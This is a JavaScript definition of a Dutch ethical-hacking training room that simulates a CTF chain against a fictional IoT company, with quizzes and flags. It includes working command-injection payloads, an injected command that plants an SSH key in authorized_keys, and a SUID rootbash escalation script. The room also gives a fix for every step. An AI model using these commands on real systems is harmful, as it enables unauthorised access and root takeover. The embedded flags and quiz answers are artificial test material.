/* Room: Eén keten van buiten naar root (leerpad Ethical hacker) */
CS.registerRoom({
  id: 'eh-keten-tot-root',
  path: 'ethical-hacker',
  order: 6.5,
  title: 'Eén keten van buiten naar root',
  icon: '🧩',
  difficulty: 'Gemiddeld',
  minutes: 100,
  level: 'Praktijk',
  checked: '2026-12-22',
  summary: 'Een losse CTF-machine naspelen als één doorlopende keten: een client-side geheim vervalsen, command injection tot RCE, een stille ingang zonder reverse shell, sporen in .bash_history en een niet-willekeurige wachtwoordgenerator, en tot slot een map die een rootproces blind leegtrekt.',
  objectives: [
    'Uitleggen waarom een geheim in client-side JavaScript geen geheim meer is, en het zelf vervalsen',
    'Command injection herkennen en aantonen met | ; && en $(...)',
    'Code-executie omzetten in een stille, blijvende ingang zonder reverse shell (SSH-sleutel in authorized_keys)',
    '.bash_history en code-comments gebruiken als gratis recon na een nieuwe shell',
    'Een "willekeurige" generator ontmaskeren die dezelfde seed gebruikt, en het gevolg benoemen',
    'Een watched folder (hot folder) herkennen als escalatieroute naar het hoogbevoegde proces dat hem leegtrekt',
  ],
  tasks: [
    {
      title: 'Taak 1 — Eén verhaal, geen losse trucjes',
      content: `
        <p>De eerdere rooms in dit leerpad behandelden losse technieken: webkwetsbaarheden, wachtwoorden kraken, Linux
        privilege escalation. Veel echte CTF-machines (en helaas ook echte incidenten) zijn geen losse technieken, maar
        één <strong>keten</strong>: elke stap levert precies genoeg op om de volgende te zetten. Deze room speelt zo'n
        keten na, met een fictief bedrijf: <strong>Kreekstroom Relaisdienst</strong>, dat IoT-sensordata doorstuurt voor
        klanten.</p>
        <p>Het patroon achter elke stap is steeds hetzelfde: je vindt een plek waar het systeem <strong>jou meer
        vertrouwt dan het zou moeten</strong>, en je misbruikt dat vertrouwen om een stap hoger te komen.</p>
        <figure class="diagram">
          <svg viewBox="0 0 760 150">
            <text x="10" y="20" font-size="13" fill="currentColor">poort met Flask</text>
            <text x="150" y="20" font-size="13" fill="currentColor">→</text>
            <text x="170" y="20" font-size="13" fill="currentColor">vervalst geheim</text>
            <text x="320" y="20" font-size="13" fill="currentColor">→</text>
            <text x="340" y="20" font-size="13" fill="currentColor">command injection</text>
            <text x="10" y="55" font-size="13" fill="currentColor">→ eigen SSH-sleutel</text>
            <text x="170" y="55" font-size="13" fill="currentColor">→</text>
            <text x="190" y="55" font-size="13" fill="currentColor">.bash_history</text>
            <text x="320" y="55" font-size="13" fill="currentColor">→</text>
            <text x="340" y="55" font-size="13" fill="currentColor">voorspelbare generator</text>
            <text x="10" y="90" font-size="13" fill="currentColor">→ su operator</text>
            <text x="150" y="90" font-size="13" fill="currentColor">→</text>
            <text x="170" y="90" font-size="13" fill="currentColor">watched folder</text>
            <text x="320" y="90" font-size="13" fill="currentColor">→</text>
            <text x="340" y="90" font-size="13" fill="currentColor">root-shell</text>
            <rect x="0" y="110" width="760" height="2" fill="var(--accent)"/>
          </svg>
          <figcaption>Elke pijl is hetzelfde verhaal: te veel vertrouwen, eenmaal te vaak.</figcaption>
        </figure>
        <div class="callout warn"><strong>Let op:</strong> alles hieronder is een gesimuleerde oefening. Command injection,
        SSH-sleutels injecteren en SUID-escalatie oefen je alleen in een eigen lab of met schriftelijke toestemming
        (anders is het computervredebreuk, art. 138ab Sr).</div>
      `,
      questions: [
        { q: 'Een scan vindt poort 31337 open, een poort die nmap niet meteen herkent. Wat is de beste eerste aanname?',
          options: ['Het is een exotische, zelfgeschreven dienst', 'Het is waarschijnlijk een heel gewone dienst (web, SSH) op een ongebruikelijk poortnummer', 'De poort is een honeypot en moet genegeerd worden', 'Een onherkende poort betekent altijd dat de scan mislukt is'],
          answer: 1,
          wrong: { 0: 'Kan, maar is zeldzaam. Begin met het gewone voordat je het exotische aanneemt.', 2: 'Dat weet je nog niet; onderzoeken, niet negeren.', 3: 'nmap herkent een dienst vaak prima met -sV, ook op een vreemd poortnummer.' },
          why: 'Een ongebruikelijk poortnummer is bijna altijd verhullende obscurity, geen andere techniek. -sV/-sC vertellen je snel wat er echt draait.',
          explain: 'Met -sC -sV op de gevonden poort zie je meteen de echte dienst, bijvoorbeeld een Flask/Werkzeug-webserver op poort 31337.' },
      ],
    },

    {
      title: 'Taak 2 — Een geheim dat de server zelf naar je toe stuurt',
      content: `
        <p>De portal van Kreekstroom heeft een minispelletje: klik het icoon weg voordat de tijd om is. De ronde is zo
        getimed dat winnen bijna onmogelijk is. Maar de regels van het spel staan niet alleen op de server: ze staan ook
        in de JavaScript die naar jouw browser gestuurd wordt, want de browser moet zelf kunnen tekenen en tellen.</p>
        <p>Bekijk de broncode hieronder (via "view source" zou jij dit ook gewoon zien):</p>
        <pre><code>const SCORE_SECRET = "kreek-loves-round-numbers";

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  await fetch("/api/score", {
    method: "POST",
    body: JSON.stringify({ score: finalScore, sig }),
  });
}</code></pre>
        <p>De server controleert een ingestuurde score met een <strong>HMAC-handtekening</strong>: een versleutelde check
        die bevestigt "deze score komt echt van mijn eigen code, met mijn eigen geheime sleutel". Dat is normaal een prima
        techniek — bij één voorwaarde: <strong>de sleutel mag nooit de browser bereiken.</strong> Alles wat de server naar
        de client stuurt, kan de client lezen, kopiëren en zelf opnieuw gebruiken.</p>
        <div class="callout danger"><strong>Client-side trust:</strong> elke keer dat een toepassing een beslissing
        (gewonnen/verloren, toegestaan/geweigerd, de prijs van een artikel) laat controleren door code die in de browser
        draait, kan een aanvaller die controle namaken. Echte validatie hoort server-side, met geheimen die de server
        nooit deelt.</div>
        <p>Omdat je de sleutel kent, hoef je het spel niet te winnen: je berekent zelf een geldige handtekening voor een
        score die je zelf kiest, en stuurt die rechtstreeks naar de API. Het lab hieronder laat zien wat de server dan
        teruggeeft als je de juiste sleutel meestuurt — en wat er gebeurt als je dat niet doet.</p>
      `,
      lab: {
        type: 'http',
        host: 'portal.kreekstroom.nm.lab',
        start: { method: 'GET', path: '/yeti.js', headers: {}, body: '' },
        routes: [
          { method: 'GET', path: '/yeti.js', status: 200, headers: { 'Content-Type': 'application/javascript' },
            body: 'const SCORE_SECRET = "kreek-loves-round-numbers";\n\nasync function submitScore(finalScore) {\n  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));\n  await fetch("/api/score", { method: "POST", body: JSON.stringify({ score: finalScore, sig }) });\n}' },
          { method: 'POST', path: '/api/score', when: [{ body: 'contains', value: 'kreek-loves-round-numbers' }], status: 200, headers: { 'Content-Type': 'application/json', 'Set-Cookie': 'session=yeti-winner-8f2a' },
            body: '{"result": "gewonnen", "note": "handtekening klopt met SCORE_SECRET - bewaar je cookie"}' },
          { method: 'POST', path: '/api/score', status: 403, headers: { 'Content-Type': 'application/json' },
            body: '{"fout": "ongeldige handtekening"}' },
          { method: 'GET', path: '/vault', when: [{ header: 'Cookie', contains: 'session=yeti-winner-8f2a' }], status: 200, headers: { 'Content-Type': 'text/plain' },
            body: 'Gefeliciteerd, winnaar.\nNM{never_trust_a_client_side_scoreboard}\n\nJe eerste echte opdracht staat in het herstelformulier van de vault: /api/recover.' },
          { method: 'GET', path: '/vault', status: 403, headers: { 'Content-Type': 'text/plain' }, body: 'Eerst winnen.' },
        ],
      },
      questions: [
        { q: 'Welke vlag staat op /vault zodra je met een vervalste, maar geldige handtekening hebt gewonnen?', answer: ['NM{never_trust_a_client_side_scoreboard}'],
          hints: ['De sleutel staat gewoon in /yeti.js.', 'Stuur een POST naar /api/score waarvan het verzoek de sleutel bevat (in dit lab is dat genoeg om "geldig" te simuleren).', 'Bewaar de cookie uit het antwoord en gebruik hem bij GET /vault.'],
          wrong: { '/^NM\\{/i': 'Bijna: controleer dat je exact de vlag van /vault overneemt, niet een andere tekst uit het antwoord.' },
          why: 'Dit is de kortste weg naar impact: één verzoek, geen brute-force, geen spelletje spelen.',
          explain: 'Zodra het verzoek de clientside-sleutel bevat, accepteert de server de score als "geldig ondertekend" en zet een sessie; die cookie opent /vault.' },
        { q: 'Waarom is het geen oplossing om de sleutel "moeilijker te vinden" te maken (bijv. verstopt in een geminificeerd bestand)?', options: ['Omdat de browser de JavaScript sowieso volledig moet kunnen lezen om hem uit te voeren', 'Omdat minificatie de sleutel versleutelt', 'Omdat een browser geen JavaScript-bestanden mag downloaden', 'Omdat dit alleen een probleem is bij Flask-servers'], answer: 0,
          wrong: { 1: 'Minificatie verkleint en hernoemt, het versleutelt niets.', 2: 'De browser moet het bestand juist wel ontvangen om het spel te laten werken.', 3: 'Het probleem zit in waar het geheim staat, niet in welk framework de server gebruikt.' },
          why: 'Obscurity (moeilijker vindbaar maken) is geen beveiliging. Alles dat de client nodig heeft om iets uit te voeren, is per definitie door de client te lezen.',
          explain: 'Een echte oplossing berekent en controleert de handtekening uitsluitend op de server, met een sleutel die nooit verstuurd wordt.' },
      ],
    },

    {
      title: 'Taak 3 — Command injection: als jouw tekst in een shell belandt',
      content: `
        <p>Op <code>/vault</code> staat een "bestanden herstellen"-formulier dat een <code>household</code>-naam
        accepteert. Achter de schermen roept de server waarschijnlijk iets aan als:</p>
        <pre><code>subprocess.run(f"/opt/kreekstroom/recover.sh {household}", shell=True)</code></pre>
        <p>Met <code>shell=True</code> geeft Python de hele samengestelde string door aan een echte shell (bash). Alles
        wat een shell speciale betekenis geeft — <code>|</code>, <code>;</code>, <code>&amp;&amp;</code>,
        <code>$(...)</code>, backticks — telt dan mee als extra commando, niet als tekst. Dat heet
        <strong>command injection</strong>: één van de meest voorkomende én gevaarlijkste kwetsbaarheden in
        webapplicaties, omdat je er direct code-executie door krijgt.</p>
        <table>
          <thead><tr><th>Payload</th><th>Werkt als</th></tr></thead>
          <tbody>
            <tr><td><code>naam; commando</code></td><td>voer sowieso ook commando uit</td></tr>
            <tr><td><code>naam | commando</code></td><td>stuur de uitvoer van naam door naar commando</td></tr>
            <tr><td><code>naam &amp;&amp; commando</code></td><td>voer commando uit als naam slaagt</td></tr>
            <tr><td><code>naam $(commando)</code></td><td>voer commando eerst uit, plak de uitvoer in naam</td></tr>
          </tbody>
        </table>
        <p>Test het lab hieronder: stuur eerst een gewone householdnaam, en daarna dezelfde naam met <code>| id</code>
        erachter geplakt.</p>
      `,
      lab: {
        type: 'http',
        host: 'portal.kreekstroom.nm.lab',
        start: { method: 'POST', path: '/api/recover', headers: { 'Cookie': 'session=yeti-winner-8f2a', 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'household=kreekzijde_12' },
        routes: [
          { method: 'POST', path: '/api/recover', when: [{ body: 'contains', value: '| id' }], status: 200, headers: { 'Content-Type': 'text/plain' },
            body: 'herstellen: kreekzijde_12\nuid=1001(relay) gid=1001(relay) groups=1001(relay)' },
          { method: 'POST', path: '/api/recover', when: [{ body: 'contains', value: '$(id)' }], status: 200, headers: { 'Content-Type': 'text/plain' },
            body: 'herstellen: kreekzijde_12_uid=1001(relay) gid=1001(relay) groups=1001(relay)' },
          { method: 'POST', path: '/api/recover', status: 200, headers: { 'Content-Type': 'text/plain' },
            body: 'herstellen: kreekzijde_12\n3 bestanden hersteld.' },
        ],
      },
      questions: [
        { q: 'Je stuurt household=kreekzijde_12 | id. Welke uitvoer bewijst de command injection?', answer: ['uid=1001(relay) gid=1001(relay) groups=1001(relay)', 'uid=1001(relay)'],
          hints: ['Dit is de uitvoer van het id-commando, niet van het herstelscript.', 'Normale invoer (zonder | id) geeft "X bestanden hersteld" terug — vergelijk de twee antwoorden.'],
          wrong: { '/^\\d+\\s*bestanden/i': 'Dat is juist de normale, onschuldige uitvoer. Zoek de regel die met uid= begint.' },
          why: 'Dat de uitvoer van een ander commando dan het herstelscript terugkomt, is het volledige bewijs: de server voert jouw ingevoerde tekst uit als shell-commando.',
          explain: 'id draait als het account relay; de server geeft dat terug naast (of in plaats van) de normale melding, omdat | id als apart commando is uitgevoerd.' },
        { q: 'Welk Python-patroon maakt deze kwetsbaarheid typisch mogelijk?', options: ['subprocess.run(command, shell=True) met gebruikersinvoer rechtstreeks in command', 'subprocess.run([command, arg1, arg2]) met een lijst van vaste argumenten', 'requests.get(url) naar een extern adres', 'json.loads(invoer) op de ingestuurde data'], answer: 0,
          wrong: { 1: 'Een argumentenlijst zonder shell=True geeft de shell geen kans om | ; && te interpreteren — dat is juist de veilige vorm.', 2: 'Een uitgaand verzoek is geen commando-uitvoering op de server zelf.', 3: 'JSON parsen voert niets uit; dat risico heet eerder insecure deserialization.' },
          why: 'shell=True plus stringopbouw uit gebruikersinvoer is de klassieke combinatie achter command injection; een argumentenlijst zonder shell is de fix.',
          explain: 'subprocess.run([\"/opt/kreekstroom/recover.sh\", household]) (zonder shell=True) geeft de householdnaam door als één argument, niet als shell-syntax.' },
      ],
    },

    {
      title: 'Taak 4 — Binnenkomen zonder reverse shell',
      content: `
        <p>De normale vervolgstap na command injection is een <strong>reverse shell</strong>: je laat de kwetsbare server
        verbinding maken terug naar jouw eigen machine voor een interactieve shell. Dat lukt niet altijd — vaak blokkeert
        een firewall uitgaand verkeer (egress filtering), zeker in bewust afgeschermde omgevingen. Dat is geen doodlopende
        weg, maar een seintje om een <strong>bestaande, toegestane ingang</strong> te zoeken.</p>
        <p>Poort 22 (SSH) stond al open. Command injection geeft je de mogelijkheid om bestanden te schrijven, dus in
        plaats van naar buiten te verbinden, kun je jezelf gewoon een geldig account geven:</p>
        <pre><code># 1. Maak lokaal een sleutelpaar
ssh-keygen -t ed25519 -f ctf_key -N ""

# 2. Zet je publieke sleutel om naar base64 (voorkomt quoting-problemen met spaties)
B64PUB=$(cat ctf_key.pub | base64 -w0)

# 3. Injecteer een commando dat je sleutel toevoegt aan authorized_keys
household=x | mkdir -p ~/.ssh &amp;&amp; echo $B64PUB | base64 -d >> ~/.ssh/authorized_keys &amp;&amp; chmod 700 ~/.ssh &amp;&amp; chmod 600 ~/.ssh/authorized_keys

# 4. Log gewoon in
ssh -i ctf_key relay@TARGET</code></pre>
        <p>Een publieke SSH-sleutel in <code>~/.ssh/authorized_keys</code> betekent in feite: "deze sleutel mag zonder
        wachtwoord inloggen". Omdat command injection je laat schrijven op de server, kun je je eigen sleutel aan die
        lijst toevoegen en daarna inloggen alsof je altijd al toegang had — stil, zonder een reverse shell die een
        firewall kan blokkeren, en zonder een wachtwoord te hoeven raden.</p>
        <div class="callout tip"><strong>Waarom base64?</strong> Een publieke SSH-sleutel bevat spaties. Rechtstreeks in
        een shell-commando plakken riskeert quoting-problemen (de shell knipt de string op de verkeerde plek af).
        Base64 kent geen spaties of speciale tekens; pas op de server zet <code>base64 -d</code> het weer terug.</div>
      `,
      questions: [
        { q: 'Welk bestand op de server bepaalt wie met een sleutel mag inloggen zonder wachtwoord?', answer: ['~/.ssh/authorized_keys', '.ssh/authorized_keys', 'authorized_keys'],
          hints: ['Het staat in de map .ssh van de gebruiker.', 'Het is een lijst van publieke sleutels die mogen inloggen.'],
          why: 'Dit is het bestand dat je via command injection aanvult: elke publieke sleutel erin mag inloggen als die gebruiker, zonder wachtwoord.',
          explain: 'authorized_keys bevat één publieke sleutel per regel; SSH vergelijkt de sleutel van de inlogpoging met deze lijst.' },
        { q: 'Reverse shell lukt niet door egress filtering. Wat is de beste volgende stap?', options: ['Opgeven: zonder reverse shell is er geen weg verder', 'Een bestaande, toegestane dienst zoeken (zoals SSH) en code-executie gebruiken om daar zelf toegang tot te krijgen', 'Steeds dezelfde reverse shell-payload blijven proberen tot het lukt', 'De scan herhalen op een ander poortbereik'], answer: 1,
          wrong: { 0: 'Een firewall die uitgaand verkeer blokkeert is een omweg, geen dood spoor.', 2: 'Herhalen verandert niets als de firewall uitgaand verkeer categorisch blokkeert.', 3: 'Een scan vindt geen nieuwe poorten die je eerdere scan al zag; het probleem zit niet in de scan.' },
          why: 'Code-executie is op zichzelf al waardevol: gebruik hem om jezelf toegang te geven tot een kanaal dat al open en toegestaan is, in plaats van een nieuw kanaal te forceren dat wordt tegengehouden.',
          explain: 'SSH stond al open; command injection liet toe om zelf een authorized_keys-regel te schrijven, zonder dat er iets naar buiten hoefde te verbinden.' },
      ],
    },

    {
      title: 'Taak 5 — .bash_history en een generator die niet willekeurig is',
      content: `
        <p>Eenmaal binnen als <code>relay</code>, is <code>.bash_history</code> altijd een van de eerste dingen die je
        bekijkt: mensen (en soms CTF-makers met opzet) vergeten dat dit bestand gewoon alles bewaart wat ooit getypt is.</p>
        <p>Verken het lab hieronder: bekijk <code>.bash_history</code>, lees het script waar die naar verwijst, en draai
        het script twee keer.</p>
      `,
      lab: {
        type: 'terminal',
        user: 'relay', host: 'relay-01',
        home: '/home/relay', cwd: '/home/relay',
        motd: 'relay@relay-01: je bent net binnengekomen via de SSH-sleutel uit taak 4. Begin met cat .bash_history.',
        fs: {
          '/home/relay/.bash_history': 'id\nls -la /opt/kreekstroom\ncat /opt/kreekstroom/keygen.py\npython3 /opt/kreekstroom/keygen.py\nsu operator\ncat /home/operator/flag_enum.txt\nexit\n',
          '/opt/kreekstroom/keygen.py': 'import random\n\n# interne notitie (NIET verwijderen voor de deploy): de seed is vast, zodat\n# support het wachtwoord van vandaag altijd kan reproduceren zonder het ergens\n# op te slaan. NM{the_key_was_hiding_in_the_comments}\nrandom.seed(90210)\nALFABET = "abcdefghjkmnpqrstuvwxyz23456789"\nwachtwoord = "".join(random.choice(ALFABET) for _ in range(12))\nprint(wachtwoord)\n',
          '/home/operator/flag_enum.txt': 'Als je dit leest zonder operator te zijn, heb je al goed gekeken.\nNM{the_key_was_hiding_in_the_comments}\n',
        },
        commands: {
          'python3 /opt/kreekstroom/keygen.py': 'vxg2k9mqrz7p',
          'python3 keygen.py': 'vxg2k9mqrz7p',
        },
      },
      questions: [
        { q: 'Je draait python3 /opt/kreekstroom/keygen.py twee keer na elkaar. Wat valt op, en wat betekent dat?', options: ['Het wachtwoord is elke keer anders: de generator is veilig', 'Het wachtwoord is beide keren exact hetzelfde: de generator is niet echt willekeurig', 'Het script crasht de tweede keer', 'Het script vraagt om een wachtwoord'], answer: 1,
          wrong: { 0: 'Controleer het echt: run het commando twee keer in het lab en vergelijk de uitvoer.', 2: 'Het script draait gewoon door.', 3: 'Het script print alleen een gegenereerd wachtwoord, het vraagt niets.' },
          why: 'De testvraag voor elke generator is: draai hem twee keer. Hetzelfde antwoord betekent een voorspelbaar geheim, geen willekeur.',
          explain: 'random.seed(90210) zet de pseudo-random generator elke keer op hetzelfde startpunt, dus random.choice(...) levert gegarandeerd dezelfde reeks tekens op.' },
        { q: 'Welke regel in keygen.py veroorzaakt dit?', answer: ['random.seed(90210)', 'seed(90210)', 'random.seed'],
          hints: ['Het is de regel direct boven het opbouwen van het wachtwoord.', 'Een vaste "seed" is de kern van het probleem.'],
          why: 'Een vaste seed is de meest voorkomende oorzaak van een generator die alleen willekeurig lijkt. Python\'s eigen secrets-module (in plaats van random) voorkomt dit juist.',
          explain: 'random.seed(90210) maakt elke volgende "willekeurige" keuze in dit proces voorspelbaar en herhaalbaar.' },
        { q: 'Welke vlag stond verstopt in een code-comment van keygen.py (en ook in het bestand van operator)?', answer: ['NM{the_key_was_hiding_in_the_comments}'],
          hints: ['cat het script in het lab en lees de regels die met # beginnen.', 'Dezelfde tekst staat ook in /home/operator/flag_enum.txt.'],
          why: 'Comments en interne notities in code lekken vaker geheimen dan ontwikkelaars beseffen — net als .bash_history, config-bestanden en oude commits.',
          explain: 'De comment boven random.seed(90210) bevat de vlag letterlijk; wie het bestand leest in plaats van alleen uit te voeren, vindt hem.' },
        { q: 'Het wachtwoord dat keygen.py teruggeeft is hetzelfde wachtwoord dat operator ooit kreeg. Welk commando gebruik je om dat account over te nemen, met dat wachtwoord bij de hand?', answer: ['su operator', 'su - operator'],
          hints: ['.bash_history laat precies zien welk commando hierna volgde.'],
          why: 'Geen bruteforce nodig: het script opnieuw draaien levert hetzelfde wachtwoord op dat het account ooit kreeg.',
          explain: 'su operator, met als wachtwoord de uitvoer van keygen.py, slaagt omdat die uitvoer deterministisch is.' },
      ],
    },

    {
      title: 'Taak 6 — Een map die zichzelf "opruimt": watched-folder escalatie',
      content: `
        <p>Als <code>operator</code> vind je een <code>README</code>: <em>"Drop whatever needs doing in maintenance/, en
        het wordt binnen een paar seconden opgepikt en uitgevoerd."</em> Dat is een rode vlag zodra je weet waar je op
        moet letten. Eerst controleer je <strong>wie</strong> dat oppikken eigenlijk doet:</p>
        <pre><code>$ ps aux | grep -i maint
root   610  /usr/bin/python3 /opt/kreekstroom/relay-maintenance-runner.py</code></pre>
        <p>Dat proces draait als <strong>root</strong>, gestart door een systemd-service (<code>User=root</code>). Alles
        wat dat script uitvoert, draait dus met rootrechten — ook als het script zelf "per ongeluk" iets van jou
        uitvoert.</p>
        <div class="callout warn"><strong>Het patroon:</strong> overal waar een <strong>laagbevoegd proces iets kan
        schrijven</strong> (een map, een bestand, een message queue) dat vervolgens door een <strong>hoogbevoegd
        proces</strong> wordt gelezen, uitgevoerd of vertrouwd, zit een potentiële escalatieroute. Dit heet soms een
        <em>watched folder</em> of <em>hot folder</em>-kwetsbaarheid. Het maakt niet uit of het een cronjob, een
        systemd-timer of een los Python-scriptje is — het principe is identiek aan de klassieke misbruikte
        <code>sudo</code>-regel of SUID-binary uit de vorige room: een hoogbevoegd proces voert iets uit dat jij
        beïnvloedt.</div>
        <p>De escalatie zelf:</p>
        <pre><code>cat &lt;&lt; 'EOF' > ~/maintenance/go.sh
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
chmod +x ~/maintenance/go.sh
sleep 5
/tmp/rootbash -p</code></pre>
        <p>We kopiëren <code>bash</code> naar een nieuwe locatie en zetten er het <strong>SUID-bit</strong> op. Normaal
        draait een programma met de rechten van wie het <em>start</em>; het SUID-bit zegt: "draai dit programma altijd
        met de rechten van de <strong>eigenaar</strong> van het bestand" — en omdat het root-proces onze kopie maakte, is
        root de eigenaar. <code>/tmp/rootbash</code> is dus een kopie van bash die altijd als root draait. De
        <code>-p</code>-vlag zorgt dat bash die verhoogde rechten ook daadwerkelijk behoudt (normaal laat bash
        SUID-rechten uit veiligheidsoverwegingen vallen, tenzij je dat expliciet vraagt).</p>
        <p>Gebruik het rekenlab hieronder om het verschil tussen de modus van een gewoon bestand en een SUID-bestand te
        zien, en beantwoord daarna de laatste vragen van deze keten.</p>
      `,
      lab: { type: 'chmod', mode: '4755' },
      questions: [
        { q: 'Welke rechten-notatie hoort bij octaal 4755 (zoals /tmp/rootbash hierboven)?', answer: ['-rwsr-xr-x', 'rwsr-xr-x'],
          hints: ['Gebruik het rekenlab: zet de schuifjes/vinkjes op 4755 en lees de notatie af.', 'De 4 vooraan is het SUID-bit; dat vervangt de x van de eigenaar door een s.'],
          why: 'De s op de plek van de eigenaar-x is het zichtbare teken van SUID: precies waar je bij een echte privilege-escalation-check naar zoekt (find / -perm -4000).',
          explain: '4755 = SUID + rwxr-xr-x: de eigenaar (root) mag lezen/schrijven/uitvoeren, groep en overig alleen lezen/uitvoeren, en het SUID-bit (4) dwingt uitvoering als eigenaar af.' },
        { q: 'Boss — Welke twee eigenschappen moeten allebei kloppen voordat "een map droppen in maintenance/" echt tot een root-shell leidt?', boss: true,
          answer: ['een hoogbevoegd proces leest de map, en jij mag erin schrijven'],
          hints: ['Denk aan wie leest (ps aux liet dat zien) en wie schrijft (operator kon in maintenance/ schrijven).', 'Beide kanten moeten kloppen: alleen schrijftoegang zonder een hoogbevoegde lezer doet niets, en andersom ook niet.'],
          wrong: { '/^root$/i': 'Dat root het proces draait is één helft; de andere helft is dat jij er zelf bestanden in mag zetten.' },
          why: 'Deze twee voorwaarden samen zijn de kern van elke watched-folder-escalatie, een misbruikte sudo-regel én een SUID-binary: ergens kan een lagere gebruiker beïnvloeden wat een hogere uitvoert.',
          explain: 'Alleen als (1) een hoogbevoegd proces iets uit een locatie leest/uitvoert én (2) jij die locatie mag beschrijven, werkt de escalatie — precies zoals bij sudo-misconfiguraties en SUID-binaries.' },
        { q: 'Wat doet /tmp/rootbash -p dat cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash alleen niet garandeert?', options: ['Het dwingt bash af om de SUID-rechten te behouden in plaats van ze bij het starten te laten vallen', 'Het maakt het bestand pas echt uitvoerbaar', 'Het voegt het SUID-bit toe aan het bestand', 'Het logt de sessie stiller weg'], answer: 0,
          wrong: { 1: 'Uitvoerbaar is het al door chmod +s op een kopie die al x-rechten had.', 2: 'Dat deed chmod +s al, in de regel ervoor.', 3: '-p gaat over rechten behouden, niet over logging.' },
          why: 'Bash is zo gebouwd dat hij standaard de eigen effectieve rechten verlaagt als die niet overeenkomen met wie het proces start (een ingebouwde, verstandige default) — -p zet dat gedrag bewust uit.',
          explain: '-p ("privileged") zegt tegen bash: behoud de effectieve user-id van het SUID-bestand (root), in plaats van hem automatisch gelijk te trekken aan wie het programma start.' },
      ],
    },

    { title: 'Taak 7 — Verdieping: wat had elke stap gestopt?', kind: 'verdieping', optional: true,
      content: `
        <p>Deze room reconstrueerde een keten van zes zwakke plekken. Elke stap had op zichzelf al gestopt kunnen worden:</p>
        <table>
          <thead><tr><th>Stap</th><th>Wat had dit gestopt?</th></tr></thead>
          <tbody>
            <tr><td>Client-side geheim</td><td>Alle scorevalidatie server-side, zonder een sleutel die naar de client gaat</td></tr>
            <tr><td>Command injection</td><td><code>subprocess.run([...])</code> zonder <code>shell=True</code>, met een argumentenlijst</td></tr>
            <tr><td>SSH-sleutel injecteren</td><td>Een webapplicatie-account dat niet mag schrijven in andermans <code>$HOME</code>; file-integrity monitoring op <code>authorized_keys</code></td></tr>
            <tr><td>.bash_history</td><td>Geen geheimen ooit als commandoregel-argument; <code>HISTFILE=/dev/null</code> voor service-accounts</td></tr>
            <tr><td>Voorspelbare generator</td><td><code>secrets</code> gebruiken in plaats van <code>random</code>, nooit een vaste seed in productie</td></tr>
            <tr><td>Watched folder</td><td>Het maintenance-proces draait niet als root, of valideert/signeert wat het uitvoert voor het draait</td></tr>
          </tbody>
        </table>
        <p>Dat is de kern van defense in depth: één gemiste maatregel is zelden fataal, een hele keten van gemiste
        maatregelen wel.</p>
      `,
      questions: [
        { q: 'Welke ENE maatregel had, als je er maar één mocht kiezen, de meeste stappen in deze keten tegelijk gestopt?', options: ['Het maintenance-proces niet als root laten draaien (least privilege)', 'Een sterker wachtwoordbeleid voor operator', 'Een nieuwere versie van bash installeren', 'Een langere sessie-cookie-levensduur'], answer: 0,
          wrong: { 1: 'Het wachtwoord van operator was het probleem niet (het was niet zwak gekozen, het was voorspelbaar gegenereerd en herbruikt) — dat lost een sterk wachtwoordbeleid niet op.', 2: 'De bash-versie speelt geen rol in dit scenario; het gaat om het SUID-bit op een kopie.', 3: 'Dat raakt geen van deze zes stappen.' },
          why: 'Least privilege op het maintenance-proces had de laatste en beslissende stap (root-shell) onmogelijk gemaakt, ook al waren de eerdere stappen al gelukt.',
          explain: 'Zelfs met een gestolen sessie, RCE en een operator-account blijft de aanvaller op gebruikersniveau als het proces dat maintenance/ leegtrekt geen root is.' },
      ],
    },
  ],
  terms: [
    { term: 'Client-side trust', def: 'Een beslissing (gewonnen/verloren, toegestaan/geweigerd) laten controleren door code die in de browser draait, waardoor een aanvaller die controle kan namaken of omzeilen.' },
    { term: 'HMAC', def: 'Een versleutelde handtekening over data met een geheime sleutel, bedoeld om te bewijzen dat data ongewijzigd is en van de houder van de sleutel komt — waardeloos zodra de sleutel uitlekt.' },
    { term: 'Command injection', def: 'Een kwetsbaarheid waarbij gebruikersinvoer ongefilterd in een shell-commando terechtkomt, zodat shell-tekens als | ; && $(...) als extra commando\'s worden uitgevoerd.' },
    { term: 'Egress filtering', def: 'Een firewallregel die uitgaand verkeer vanaf een server beperkt, waardoor een reverse shell vaak niet naar buiten kan verbinden.' },
    { term: 'authorized_keys', def: 'Bestand in ~/.ssh/ met publieke SSH-sleutels die zonder wachtwoord mogen inloggen als die gebruiker.' },
    { term: '.bash_history', def: 'Bestand dat eerder getypte shell-commando\'s bewaart — een gratis bron van aanwijzingen na elke nieuwe shell.' },
    { term: 'Deterministische generator', def: 'Een "willekeurige" generator die bij een vaste seed of invoer altijd dezelfde uitkomst geeft, en dus geen echte willekeur biedt.' },
    { term: 'Watched folder / hot folder', def: 'Een map die automatisch door een ander (vaak hoogbevoegd) proces wordt gelezen of uitgevoerd; schrijftoegang tot zo\'n map is dan een escalatieroute.' },
    { term: 'SUID-bit', def: 'Bestandsrecht dat een programma laat draaien met de rechten van de eigenaar van het bestand, niet van wie het uitvoert.' },
  ],
  resources: [
    { title: 'OWASP: Command Injection', url: 'https://owasp.org/www-community/attacks/Command_Injection' },
    { title: 'GTFOBins', url: 'https://gtfobins.github.io/' },
    { title: 'TryHackMe — oefen verder met vergelijkbare machines', url: 'https://tryhackme.com/' },
  ],
});
